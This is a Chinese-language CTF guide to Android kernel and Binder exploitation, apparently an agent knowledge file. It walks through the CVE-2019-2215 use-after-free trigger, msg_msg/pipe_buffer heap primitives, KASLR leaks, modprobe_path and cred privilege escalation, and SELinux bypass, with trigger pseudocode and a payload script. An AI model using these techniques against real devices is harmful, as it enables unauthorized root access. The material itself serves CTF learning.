---
title: CTF Pwn - Android 内核与 Binder 漏洞利用
categories:
  - pwn
  - mobile
topics:
  - Android kernel
  - binder
  - CVE-2019-2215
  - msg_msg
  - pipe_buffer
  - modprobe_path
  - SELinux
signals:
  - boot.img
  - vmlinux
  - 内核模块 ioctl
  - binder
  - adb push
  - KASAN
load_when: 题目给出 Android boot.img、vmlinux 或内核模块，需要通过 UAF/越界读写拿到 root 或读取 /data 下的 flag。
---

# CTF Pwn - Android 内核与 Binder 漏洞利用

> **适用版本**: Android 内核 4.4 – 6.6（goldfish/ranchu、Pixel GKI 5.10/6.1 常见）
> **最后更新**: 2026-12-14
> **覆盖**: boot.img 解包、GKI 配置判读、Binder UAF（CVE-2019-2215）的 epoll 生命周期、msg_msg 段链与 pipe_buffer ops 劫持、KASLR 泄露信道、modprobe_path/cred 提权、SELinux 收尾、5.10/6.1 的堆硬化影响
> **参考**: Project Zero Bad Binder、Android 安全公告、GKI 文档、CVE-2022-0847
> **边界**: Binder 协议与驱动逆向见 `knowledge/pwn-android-binder.md`；跨缓存堆喷与通用 slab 布局见 `knowledge/pwn-kernel-heap-cross-cache.md`；只改 cred 指针的利用见 `knowledge/pwn-dirtycred.md`

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 附件含 `boot.img`、`vmlinux`、`system.img`、`vendor.img`，或一个 `.ko` 加启动脚本。
- 题面出现「Android 内核」「Binder」「goldfish」「adb」「GKI」「/data/local/tmp」等词。
- 给了 `run.sh`，里面是 `qemu-system-aarch64 -kernel Image -append ...`，或直接给 `emulator` 配置。
- 目标明确：在非 root shell 里执行 exp，读 `/data/flag`，或直接要 `uid=0`。

### 5 分钟检查清单

```bash
# 1. 解 boot.img（Android 10+ 多为 vendor_boot + boot 双分区）
unpack_bootimg --boot_img boot.img --out boot_out
file boot_out/kernel            # Image / Image.gz / Image.lz4
extract-vmlinux boot_out/kernel > vmlinux

# 2. 内核版本、编译器与配置
strings vmlinux | grep -m1 "Linux version"
strings vmlinux | grep -m1 "Android"
# 有 /proc/config.gz：zcat /proc/config.gz | grep -E "KASLR|CFI|KASAN|SLAB_FREELIST|INIT_ON_ALLOC|BINDER"

# 3. 模块与设备
modinfo ./vuln.ko
strings ./vuln.ko | grep -E "/dev/|ioctl|proc|sys/"

# 4. 启动参数与文件系统
grep -E "qemu|-append|console|init=" run.sh
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 只给 `vuln.ko` 加 `insmod` | 直接打模块的 ioctl/read/write，先逆结构体 |
| 只给 `boot.img`、无模块 | 复现已知 CVE（binder、ashmem、n_tty、pipe） |
| 内核日志有 KASAN 报错 | 调试环境，报错里的 `kmalloc-*` 直接给出对象大小 |
| `/proc/kallsyms` 全 0 | KASLR 开启，必须泄露；非 root 读不到符号 |
| 启动参数带 `nokaslr` | 出题人希望你专注逻辑，偏移可写死，但远程仍要处理 |
| `/sys/fs/selinux/enforce` 为 1 | 提权后还要处理 SELinux 才能读 flag |
| 给了 `/dev/binderfs` 挂载点 | 5.10+ GKI 的 binderfs，注意 `binder-control` 新建节点的流程 |
| 镜像里有 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON` | 未初始化内存泄露基本失效，改打 UAF/越界 |

## 核心知识点

### 1. Android 内核题的环境

典型 QEMU 启动（CTF 常用 `virt` 机器）：

```bash
qemu-system-aarch64 \
  -M virt -cpu cortex-a57 -m 2G -nographic \
  -kernel arch/arm64/boot/Image \
  -append "console=ttyAMA0 root=/dev/vda rw" \
  -drive file=rootfs.img,format=raw,if=virtio \
  -s
```

真机或模拟器上：

```bash
adb push exp /data/local/tmp/exp
adb shell "chmod +x /data/local/tmp/exp && cd /data/local/tmp && ./exp"
```

两者差异在于：QEMU 题通常能拿到完整 `vmlinux` 与 `System.map`，符号偏移直接可查；真机题（Pixel/GKI）只有 `boot.img`，需要从镜像里提取 `vmlinux`，再用 `pahole` 或 BTF 还原结构体偏移。CTF 里安卓题九成是 QEMU + 自编译内核，剩下才是真机 GKI 复现已知 CVE。

Android 10 之后启动链变成「boot.img（kernel + generic ramdisk）+ vendor_boot.img（vendor ramdisk + dtb）」，`unpack_bootimg` 会分两个目录输出；只解 `boot.img` 拿不到 `dtb` 时，QEMU 启动参数里的 `-dtb` 会失败，这是新手第一个坑。

### 2. 内核模块题的通用结构

```c
static long vuln_ioctl(struct file *f, unsigned int cmd, unsigned long arg) {
    struct request req;
    if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
        return -EFAULT;
    switch (cmd) {
    case ALLOC: return alloc_obj(req.size);
    case FREE:  return free_obj(req.idx);
    case EDIT:  return edit_obj(req.idx, req.data, req.size);   // 常见漏洞点
    case SHOW:  return show_obj(req.idx, req.data, req.size);   // 常见信息泄露点
    }
    return -EINVAL;
}
```

高频漏洞按出现频率排：`copy_from_user` 的长度没校验（越界写）、`kfree` 后指针没置空（UAF）、引用计数漏减（double free）、`ioctl` 的 `arg` 被直接当内核指针用（任意写）、`kmalloc(size)` 与 `kfree` 的对象大小不一致（跨缓存）。

### 3. 时效性：当前版本窗口与失效分层

- **Android 4.4–4.9（2016–2019，老 goldfish）**：`binder_thread` 的 `wait_queue_head` 生命周期缺陷存在，CVE-2019-2215 可直接复现；4.14.114、4.19.39、5.0.13 起官方修复，之后的 LTS 不再可用。
- **Android 5.4 GKI（2020 起，Pixel 5 一代）**：`/dev/binder` 仍默认存在，`CONFIG_SLAB_FREELIST_HARDENED`、`CONFIG_SLAB_FREELIST_RANDOM` 在部分机型打开；堆喷从「同尺寸稳定命中」退化为「多次尝试 + 命中判定」。
- **Android 5.10 GKI（2021 起）**：默认引入 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON`（Pixel 系列），未初始化栈/堆泄露失效；`CONFIG_CFI_CLANG` 成为默认，函数指针劫持需找类型兼容的调用点；arm64 默认 `CONFIG_SHADOW_CALL_STACK`，栈溢出打 ROP 基本不成立，改打数据指针。
- **Android 6.1 GKI（2023 起，Pixel 7/8）**：`CONFIG_RANDOM_KMALLOC_CACHES`（6.6 合入后进入部分 GKI 分支）让 `kmalloc-*` 拆成多个随机缓存，跨缓存堆喷进一步受限；`CONFIG_ARM64_MTE` 在内核侧未默认，用户态 MTE 先于内核落地。
- **6.6+ 主线（2024–2026）**：`CONFIG_SLAB_VIRTUAL` 在部分发行版实验；GKI 6.6 分支的 `CONFIG_HARDENED_USERCOPY`、`CONFIG_FORTIFY_SOURCE` 全开，`copy_*_user` 的越界会被直接 panic，题目若开着 KASAN 反而更容易定位。
- **已失效的旧结论**：①「`/proc/kallsyms` 可以当 root 读符号」——Android 8+ 非 root 全 0，root 也要 `kptr_restrict=0`；②「`modprobe_path` 在任何 Android 上都能触发」——Android 10+ 的 `modprobe` 路径常被 `SELinux` 限制，且部分 GKI 用 `call_usermodehelper` 的受限路径；③「`Dirty Pipe` 通杀」——只影响 5.8–5.16.11（含 5.10 GKI 早期），5.15.25/5.16.11 后修复；④「4.19/5.4 可以打 CVE-2019-2215」——补丁已进 LTS。
- **当前 CTF 主流**：自定义 5.10/6.1 内核加 `CONFIG_KASAN=y`、`nokaslr` 开调试；真机题退化为「给定 CVE + 泄漏点」的复现，考的是偏移对齐与堆布局，而不是从零挖洞。
- **判据**：拿到 `vmlinux` 先看 `Linux version` 与 `CONFIG_*`；`system.map` 存在且未 strip 时，优先用符号偏移；只有 `boot.img` 时，`strings` 找 `Linux version` 与编译日期，按 AOSP 分支表反推补丁状态。

### 4. Binder UAF：epoll 等待队列与对象生命周期

`binder_thread` 里有一个 `wait_queue_head_t wait`。`binder_poll()` 调 `poll_wait(file, &thread->wait, wait)`，epoll 在 `ep_ptable_queue_proc` 里分配 `eppoll_entry`，把 `whead` 指向 `&thread->wait`，并把自己的 `wait` 节点挂进这个队列。

漏洞路径：

1. `epoll_ctl(epfd, EPOLL_CTL_ADD, binder_fd, &ev)`：`eppoll_entry->whead = &thread->wait`，等待队列里出现 epoll 的节点。
2. `ioctl(binder_fd, BINDER_THREAD_EXIT, 0)`：`binder_thread` 被释放，但 `eppoll_entry->whead` 仍指向已释放内存里的 `wait`。
3. 后续任一 `epoll_ctl(EPOLL_CTL_DEL)` 或 `close(epfd)` 触发 `remove_wait_queue(eppoll_entry->whead, ...)`，对悬空 `whead` 做自旋锁与链表操作，形成 UAF 写。

利用细节：

- 释放的对象是 `binder_thread`（4.4–4.9 上与 `kmalloc-512`/`kmalloc-1k` 对齐，取决于内核配置），喷 `msg_msg` 时要按 `KASAN` 报告或 `/proc/slabinfo` 反推桶大小。
- `eppoll_entry` 本身没被释放，`remove_wait_queue` 的写点落在「被喷对象里的 `wait.lock` 与 `task_list` 字段」上；把这两个字段摆成可控值，就能把一次链表删除变成「向目标地址写一个指针」。
- Project Zero 的在野链用 `iovec`（`readv`/`writev` 的临时数组）做同尺寸占位，配合 `add_key` 稳定堆布局；CTF 里更常用 `msg_msg`，因为它可读回、可判命中。
- `BINDER_THREAD_EXIT` 之后再调用 `epoll_ctl(DEL)` 的时序不能反：先 DEL 再 EXIT 只会正常摘链，不产生悬空。
- 触发前要确认 `/dev/binder` 可打开（`open("/dev/binder", O_RDONLY)` 返回 ≥0），部分题目用 `binderfs`，需要先 `ioctl(BINDER_CTL_ADD)` 建节点。

### 5. msg_msg 的段链与越界读长度

`msg_msg` 是内核题最通用的「可控大小 + 可控内容 + 可读回」对象：

```c
struct msg_msg {
    struct list_head m_list;  // 0x00
    long m_type;              // 0x10
    size_t m_ts;              // 0x18  消息总长度
    struct msg_msgseg *next;  // 0x20  段链
    void *security;           // 0x28
};                            // 数据从 0x30 开始
```

- 单条消息数据 ≤ `DATALEN_MSG = PAGE_SIZE - sizeof(struct msg_msg)`（4K 页上是 4048 字节）时只有一段；超过时 `alloc_msg()` 按 `DATALEN_SEG = PAGE_SIZE - sizeof(struct msg_msgseg)` 分配后续段，用 `next` 串成单向链表。
- `msgrcv(..., MSG_COPY)`（需 `CONFIG_CHECKPOINT_RESTORE`）可以不改队列地读回内容，是 CTF 里最常用的「读原语」；没有 `MSG_COPY` 时只能用 `MSG_COPY|IPC_NOWAIT` 的替代实现或 `msgrcv` 后重发。
- 典型利用：UAF 覆盖 `m_ts` 为超大值 → `msgrcv` 按 `m_ts` 拷贝，越过当前段读进下一段（甚至相邻对象），泄露堆指针；再把 `next` 改成目标地址，`store_msg` 沿段链把任意内核地址的数据拷回用户态。
- 段链的坑：第二段的 `next` 在 `msg_msgseg` 的 0x00 偏移，数据从 0x08 开始；改 `next` 时目标地址要写成「段起始」，否则会错位 8 字节。
- 释放侧：`msgrcv` 取走消息后 `free_msg` 逐段 `kfree`；想保留对象做 UAF，用 `MSG_COPY` 读、不取走。

### 6. pipe_buffer 与 ops 劫持

```c
struct pipe_buffer {          // x86-64 / arm64 均为 0x28
    struct page *page;        // 0x00
    unsigned int offset;      // 0x08
    unsigned int len;         // 0x0c
    const struct pipe_buf_operations *ops;  // 0x10
    unsigned int flags;       // 0x18
    unsigned long private;    // 0x20
};
```

- `pipe_buffer->ops` 指向 `anon_pipe_buf_ops`（内核 .data 段），泄露它就是内核基址；覆盖它则可在 `pipe_release`/`pipe_read` 时调用伪造的 `->release`/`->confirm`，但 5.10+ 的 CFI 会检查函数签名。
- 更稳的用法是「只读 ops 做泄露，不劫持」：UAF/越界读把 8 字节 ops 读回，减去 `anon_pipe_buf_ops` 的符号偏移即得基址。
- `Dirty Pipe`（CVE-2022-0847）：`copy_page_to_iter_pipe`/`push_pipe` 没有初始化 `pipe_buffer->flags`，残留的 `PIPE_BUF_FLAG_CAN_MERGE` 让后续 `write` 直接写进只读文件的 page cache；影响 5.8–5.16.11，Android 5.10 GKI 早期版本在内。
- 堆喷时 `pipe_buffer` 数组按页分配（默认 16 个 buffer = 0x280，落在 `kmalloc-1k` 附近），改 `pipe` 大小（`fcntl(F_SETPIPE_SZ)`）可以换桶。

### 7. KASLR 泄露：可用的信道与各自前提

- **含指针对象的读回**：`msg_msg->m_list.next/prev`（堆地址）、`pipe_buffer->ops`（内核 .data）、`seq_operations->start/next`（打开 `/proc/self/stat` 等后分配）、`tty_struct->ops`（可打开 `/dev/ptmx` 时）。这一类最稳，前提是有 UAF 且能读回。
- **未初始化内存**：模块 `SHOW` 把栈上 `struct` 整块 `copy_to_user`，或 `kmalloc` 未清零就回读。5.10+ GKI 的 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON` 会让它失效，先确认配置。
- **`wait4` 的角色**：它本身不返回内核地址，作用是「精确控制子进程退出与回收时序」——在 `BINDER_THREAD_EXIT` / `close` 前后用 `wait4(pid, &st, WUNTRACED, NULL)` 卡住执行顺序，让堆喷窗口稳定；把 `rusage` 指针传 `NULL` 可以少一次用户态拷贝，减少噪点。
- **`shm` 的角色**：`shmget`/`shmat` 创建的 `shmid_kernel` + `shm_file_data` 是稳定的堆喷载体（大小可按 `shmget(size)` 调），也可作为「跨进程共享的可写缓冲区」存放伪造结构；它不直接泄露地址，泄露仍靠读回含指针的对象。旧内核 `/proc/sysvipc/shm` 曾打印内核指针，4.x 之后已脱敏。
- **读 `/proc/kallsyms`**：非 root 全 0；root 且 `kptr_restrict=0` 才有符号。不要把 `nokaslr` 当远程前提。
- **偏移获取**：有 `System.map` 直接查；只有 `vmlinux` 时 `nm vmlinux | grep anon_pipe_buf_ops`；两者都没有时，用 `pahole` 从 BTF 拿结构体偏移，再按内核版本从公开符号表推。

### 8. 提权路径与 SELinux

| 目标 | 手法 | 前提 |
| --- | --- | --- |
| 当前进程 cred | 任意写把 `cred->uid/gid/euid/egid` 置 0 | 知道 `task_struct->cred` 偏移，或能扫内存找 cred 魔数 |
| `init_cred` | 把 `current->cred` 指向 `init_cred` | 有 `current` 地址 + `init_cred` 偏移 |
| `modprobe_path` | 覆盖为 `/data/local/tmp/x`，执行未知格式文件触发 | 路径可执行、长度 ≤ 256、SELinux 放行 |
| `core_pattern` | 覆盖为 `|/data/local/tmp/x`，触发 core dump | `core_pattern` 未被只读保护 |
| `selinux_state` | 写 `enforcing=0` | 已知结构体偏移 |
| `cred->security` | 直接改 SID 为 `u:r:shell:s0` 或 `init` | 需要 cred 地址 |

Android 特有：`uid=0` 不等于能读 `/data/flag`。Android 10+ 的 `/data` 是 `system_data_file` 上下文，`shell` 域即使 root 也可能被 `neverallow` 挡住；稳妥做法是提权后先读 `/sys/fs/selinux/enforce`，能写就写 0，不能写就改 `cred->security` 指向 `init` 的 SID，或直接用任意读从内核内存里把 flag 读出来（很多题把 flag 放在 `init` 进程的内存里）。

### 9. 缓解措施与对应打法

| 缓解 | 影响 | 打法 |
| --- | --- | --- |
| KASLR | 基址随机 | 先泄露（ops/堆指针），再算偏移 |
| CFI（`CONFIG_CFI_CLANG`） | 间接调用类型检查 | 改数据指针（cred、modprobe_path），不改函数指针 |
| SCS（shadow call stack） | 返回地址双写 | 不打栈溢出，打堆/对象 |
| MTE（ARMv8.5+） | UAF 触发 tag fault | 改打逻辑漏洞/越界写，或先关 MTE |
| SLAB_FREELIST_HARDENED | freelist 指针编码 | 用可读回对象判命中，别盲喷 |
| SLAB_FREELIST_RANDOM | 分配顺序随机 | 多喷多试，按命中率调数量 |
| RANDOM_KMALLOC_CACHES（6.6+） | 同尺寸分桶 | 用 `msg_msg` 这类固定 API 的对象，别依赖 `kmalloc` 直配 |
| INIT_ON_ALLOC | 分配清零 | 放弃未初始化泄露，改 UAF |
| HARDENED_USERCOPY | `copy_*_user` 越界检查 | 泄露长度要精确，避免跨对象大拷贝 |

## 攻击链与解题流程

### Step 1：判定题型与确认环境

**前置条件**：拿到附件，能 `file`、`strings`、`unpack_bootimg`；目标机可 `adb shell` 或 QEMU 可启动。

**命令**：

```bash
unpack_bootimg --boot_img boot.img --out boot_out
extract-vmlinux boot_out/kernel > vmlinux
strings vmlinux | grep -m1 "Linux version"
grep -aE "CONFIG_(KASLR|CFI_CLANG|SLAB_FREELIST_HARDENED|INIT_ON_ALLOC|BINDER)" boot_out/* 2>/dev/null
```

**预期输出**：`Linux version 5.10.x-android...`；配置行里能看到 `CONFIG_SLAB_FREELIST_HARDENED=y`、`CONFIG_CFI_CLANG=y` 之类的键值；`vmlinux` 能被 `nm` 读出符号（未 strip）。

**失败分支**：① `extract-vmlinux` 解不出，说明是 `Image.lz4`，先 `lz4 -d` 再解；② `nm` 报 `no symbols`，说明 strip 过，改用 `System.map` 或 BTF 还原；③ 配置读不到，进系统后 `zcat /proc/config.gz`，或从 `/sys/kernel/debug/` 找。

### Step 2：本地起调试内核并取符号

**前置条件**：有 `rootfs.img` 或 `initramfs`；本机装了 `qemu-system-aarch64`、`gdb-multiarch`。

**命令**：

```bash
qemu-system-aarch64 -M virt -cpu cortex-a57 -m 2G -nographic \
  -kernel Image -append "console=ttyAMA0 root=/dev/vda rw nokaslr" \
  -drive file=rootfs.img,format=raw,if=virtio -s -S &

gdb-multiarch vmlinux -ex "target remote :1234" \
  -ex "b vuln_ioctl" -ex "c"
```

**预期输出**：QEMU 停在第一条指令，`continue` 后串口打印内核启动日志；`gdb` 在 `vuln_ioctl` 命中时打印 `$x0`（file）、`$x1`（cmd）、`$x2`（arg）。

**失败分支**：① `-s -S` 连不上，检查端口 1234 是否被占；② 断点不命中，说明模块符号没加载，先 `cat /proc/modules` 找基址再加偏移；③ 内核 panic 在 `init`，多半是 `-append` 少了 `root=` 或 `init=`。

### Step 3：构造 UAF 并稳定复用

**前置条件**：确认漏洞类型（模块 UAF / binder CVE）；知道目标对象大小。

**命令**（binder 路线，伪代码）：

```c
int bfd = open("/dev/binder", O_RDONLY);
int epfd = epoll_create(1);
struct epoll_event ev = { .events = EPOLLIN };
epoll_ctl(epfd, EPOLL_CTL_ADD, bfd, &ev);   // 挂等待队列
ioctl(bfd, BINDER_THREAD_EXIT, 0);          // 释放 binder_thread
spray_msg(0x200, payload, N);               // 用 msg_msg 占位
epoll_ctl(epfd, EPOLL_CTL_DEL, bfd, &ev);   // 触发 remove_wait_queue
```

**预期输出**：`msgrcv` 读回的 `m_list`/`m_ts` 出现异常值（被 epoll 写坏），或 `KASAN` 报 `use-after-free` 落在 `binder_thread` 的 `wait` 偏移。

**失败分支**：① 没反应，说明对象大小不对，按 `KASAN` 报告改 `msg_msg` 的 `size`；② 命中但不稳定，增加喷的数量并改用 `MSG_COPY` 读回判命中；③ `EPOLL_CTL_DEL` 直接崩，说明写点落在不可写地址，调整喷的内容让 `wait.lock` 指向可写页。

### Step 4：泄露内核基址与定位 cred

**前置条件**：有一个可读回的含指针对象；知道目标符号的偏移。

**命令**：

```c
// 读 pipe_buffer->ops 泄露
uint64_t ops = *(uint64_t *)(leaked + 0x10);
uint64_t kbase = ops - ANON_PIPE_BUF_OPS_OFF;

// 或者读 msg_msg->m_list.next 拿堆地址，再按 task_struct 扫 cred
uint64_t heap = *(uint64_t *)(leaked + 0x00);
```

**预期输出**：`kbase` 末三位为 0（页对齐），与 `nm vmlinux | grep _text` 的偏移一致；`heap` 落在 `0xffff...` 的内核直接映射区。

**失败分支**：① `kbase` 不对齐，说明 `ops` 偏移取错，用 `pahole -C pipe_buffer vmlinux` 复核；② 堆地址是 `0xffff8880...` 之外的值，说明读到的是用户态指针，检查 UAF 是否真的命中；③ 泄露一读就崩，改用 `MSG_COPY` 只读不取走。

### Step 5：任意写提权并处理 SELinux

**前置条件**：有任意写（或伪造 `pipe_buffer` 的 `release`）；知道 `modprobe_path` 或 `cred` 偏移。

**命令**：

```bash
# modprobe_path 路线：先写路径，再触发未知格式
echo -ne "/data/local/tmp/x\0" | dd of=/dev/null   # 实际由 exp 写入内核
printf '\xff\xff\xff\xff' > /data/local/tmp/trigger
chmod +x /data/local/tmp/trigger /data/local/tmp/x
/data/local/tmp/trigger
```

```sh
#!/system/bin/sh
chmod 666 /data/flag
cat /data/flag > /data/local/tmp/out
```

**预期输出**：`id` 显示 `uid=0(root)`；`/data/local/tmp/out` 里有 flag；`getenforce` 若仍 `Enforcing`，读文件可能被拒。

**失败分支**：① `trigger` 执行后没反应，检查 `modprobe_path` 是否写对（长度、结尾 `\0`）、`/data` 是否 `noexec`；② 提权成功但读不到 flag，改 `selinux_state` 或 `cred->security`；③ 写 `cred` 后进程被杀，说明改到了只读页，改用 `commit_creds(prepare_kernel_cred(0))` 的 ROP/JOP 路线（有 SCS 时不成立）。

## 常见变体与绕过

- **只给 CVE 编号**：先按内核版本查补丁状态，`grep` AOSP 安全公告的修复提交，再决定复现哪条链。
- **KASAN 全开**：把 KASAN 报错当向导，直接给出对象大小与调用栈，省去反推。
- **CFI 挡住函数指针劫持**：改数据（cred、`modprobe_path`、`selinux_state`），不改 `ops`。
- **SCS 开启**：放弃栈溢出 ROP，改打 `msg_msg`/`pipe_buffer` 的对象复用。
- **MTE 开启**：UAF 触发 tag fault，先 `prctl(PR_SET_TAGGED_ADDR_CTRL, 0, ...)` 关用户态 MTE，再找内核侧逻辑漏洞。
- **`userfaultfd` 被禁**：改用 `FUSE`、`msgsnd` 阻塞、`pipe` 填满做时序竞争。
- **`/dev/binder` 不可用**：改打 `ashmem`、`n_tty`、`binderfs` 的 `BINDER_CTL_ADD` 路径。
- **`modprobe_path` 不可写**：转 `core_pattern`（`|/path` 形式）或 `poweroff_cmd`。
- **SELinux 严格 enforcing**：先提权再改 `selinux_state`；或直接内核读 flag，绕开文件权限。
- **只有 `boot.img` 没有 `vmlinux`**：用 `vmlinux-to-elf` 从 `Image` 恢复符号，或用 `pahole` 从 BTF 取结构偏移。
- **GKI 5.10/6.1 的随机 kmalloc 缓存**：改用 `msg_msg`、`pipe_buffer`、`sk_buff` 这类固定 API 的对象，别指望同尺寸 `kmalloc` 直配。
- **多核竞争题**：用 `sched_setaffinity` 绑核，减少时序抖动；`wait4` 控制子进程退出点。

## 工具与脚本模板

- `unpack_bootimg`（AOSP `mkbootimg` 包）：解 `boot.img`/`vendor_boot.img`，输出 `kernel`、`ramdisk`、`dtb`。
- `extract-vmlinux`：从压缩内核镜像还原 ELF，配合 `nm` 取符号。
- `vmlinux-to-elf`：从 stripped `Image` 恢复符号与节表，适合只有 `boot.img` 的题。
- `pahole`：读 BTF/DWARF，输出结构体字段偏移（`pahole -C msg_msg vmlinux`）。
- `gdb-multiarch` + `pwndbg`/`gef`：远程调试 QEMU，`target remote :1234`。
- `qemu-system-aarch64`：本地复现，`-s -S` 开 gdb stub，`-append nokaslr` 调试。
- `adb`：推送 exp、抓 `dmesg`、`adb shell` 交互。
- Android NDK 的 `aarch64-linux-android*-clang`：静态编译 exp，避免设备 libc 差异。
- `pwntools`：通过 `process(["adb","shell",...])` 或 `remote` 交互。
- `syzkaller`：内核 fuzzing，复现题找 PoC 时有用。
- `KASAN` 符号化脚本：把 `dmesg` 里的地址按 `vmlinux` 解析成函数名。
- `checksec`/`readelf`：确认内核镜像的架构、节表与编译选项。

```python
#!/usr/bin/env python3
"""从 System.map / nm 输出里查符号偏移（只读，不修改任何文件）。"""
import re
import sys
from pathlib import Path

WANT = ["anon_pipe_buf_ops", "modprobe_path", "init_cred", "selinux_state", "core_pattern"]


def load_map(path: Path):
    table = {}
    for line in path.read_text(errors="ignore").splitlines():
        m = re.match(r"^([0-9a-fA-F]+)\s+\S\s+(\S+)$", line.strip())
        if m:
            table[m.group(2)] = int(m.group(1), 16)
    return table


def main(map_path: str):
    table = load_map(Path(map_path))
    if not table:
        print("未解析到符号，确认文件是 System.map 或 nm 输出")
        return 1
    base = min((v for k, v in table.items() if k in ("_text", "stext")), default=0)
    for name in WANT:
        addr = table.get(name)
        if addr is None:
            print(f"{name:24s} 未找到（可能被 strip 或未编入）")
        else:
            print(f"{name:24s} {addr:#x}  offset={addr - base:#x}")
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1] if len(sys.argv) > 1 else "System.map"))
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 忘记 KASLR | 本地通、远程崩 | 先泄露基址，再算偏移 |
| 堆喷对象大小不匹配 | UAF 占位失败 | 按 KASAN 报告或 `/proc/slabinfo` 反推桶大小 |
| 模块符号偏移写死 | 换内核版本失效 | 从题给 `vmlinux`/`System.map` 取偏移 |
| SELinux 未处理 | `uid=0` 仍读不到 flag | 改 `selinux_state` 或 `cred->security` |
| exp 动态链接 | 设备上 `not found` | NDK 静态编译 |
| `modprobe_path` 路径不可执行 | 触发无反应 | 检查 `noexec`、路径长度、结尾 `\0` |
| `EPOLL_CTL_DEL` 顺序反了 | 无 UAF | 先 `BINDER_THREAD_EXIT` 再 DEL |
| `msg_msg` 段链偏移错 | 任意读 8 字节错位 | 段数据从 `msg_msgseg+8` 开始 |
| `MSG_COPY` 未开 | `msgrcv` 报 `EINVAL` | 确认 `CONFIG_CHECKPOINT_RESTORE` |

## 进阶方向

- `io_uring`、`nftables`、`netfilter` 的 UAF 与越界。
- CFI 下的 JOP/COOP 链构造。
- MTE 绕过与硬件辅助利用。
- WebView → Binder → 内核的完整逃逸链。
- `seccomp` + 命名空间下的容器逃逸。
- GKI 6.x 的 `RANDOM_KMALLOC_CACHES` 对堆喷的影响量化。

## 参考来源

- [Project Zero: Bad Binder（CVE-2019-2215）](https://projectzero.google/2019/11/bad-binder-android-in-wild-exploit.html) — 访问于 2026-12-14
- [Android 安全公告 2019-10](https://source.android.com/docs/security/bulletin/2019-10-01) — 访问于 2026-12-14
- [利用 msg_msg 结构体进行提权](https://unrav31.github.io/2022/09/27/li-yong-msg-msg-jie-gou-ti-jin-xing-ti-quan/) — 访问于 2026-12-14
- [Dirty Pipe 漏洞分析](https://dirtypipe.cm4all.com/) — 访问于 2026-12-14
- [Linux 内核 self-protection 文档](https://docs.kernel.org/security/self-protection.html) — 访问于 2026-12-14
- [Android 通用内核镜像（GKI）](https://source.android.com/docs/core/architecture/kernel/generic-kernel-image) — 访问于 2026-12-14
- [binderfs 文档](https://docs.kernel.org/admin-guide/binderfs.html) — 访问于 2026-12-14
- [SLUB 分配器与 freelist 硬化](https://docs.kernel.org/mm/slab.html) — 访问于 2026-12-14
- [ARM64 内存标签（MTE）](https://docs.kernel.org/arch/arm64/memory-tagging-extension.html) — 访问于 2026-12-14
- [syzkaller 内核 fuzzing](https://github.com/google/syzkaller) — 访问于 2026-12-14
